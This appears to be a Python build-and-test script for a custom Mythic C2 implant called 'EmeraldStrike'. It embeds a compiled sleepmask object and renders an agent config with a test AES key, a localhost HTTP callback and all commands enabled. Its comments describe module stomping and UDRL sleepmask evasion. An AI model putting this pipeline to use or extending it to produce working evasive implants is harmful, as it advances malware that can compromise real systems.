# P4-C live gate build: module-stomp + UDRL sleepmask + BeaconGate.
# Renders config with sleep_mask=udrl and the embedded sleepmask COFF,
# then builds with --module-stomp. Run from WSL with /tmp/esvenv python.
import importlib.util, pathlib, sys

BASE = pathlib.Path("/mnt/d/CyberSecurity/SharedDisk/MALDEV/Mythic Development/Agents/EmeraldStrike/Payload_Type/emeraldstrike/emeraldstrike")

spec = importlib.util.spec_from_file_location("esbuild", BASE / "build" / "esbuild.py")
esbuild = importlib.util.module_from_spec(spec)
sys.modules["esbuild"] = esbuild
spec.loader.exec_module(esbuild)

coff = (BASE / "tests" / "gate" / "sleepmask.x64.o").read_bytes()
coff_hex = ",".join(f"0x{b:02x}" for b in coff)
coff_define = (
    f"#define SLEEPMASK_COFF_SIZE {len(coff)}\n"
    f"static const unsigned char SLEEPMASK_COFF[{len(coff)}] = {{{coff_hex}}};"
)

cfg = esbuild.Config(
    uuid="22222222-2222-2222-2222-222222222222",
    aes_key=bytes.fromhex("4142434445464748494a4b4c4d4e4f505152535455565758595a616263646566"),
    host="http://127.0.0.1", port=8080,
    interval_s=1, jitter_pct=0, transport="http",
    commands=list(esbuild.COMMANDS.keys()),
    sleep_mask="udrl",
    sleepmask_coff_define=coff_define,
)
esbuild.render_config(cfg)
print(f"RENDER_OK udrl sleepmask coff={len(coff)} bytes")
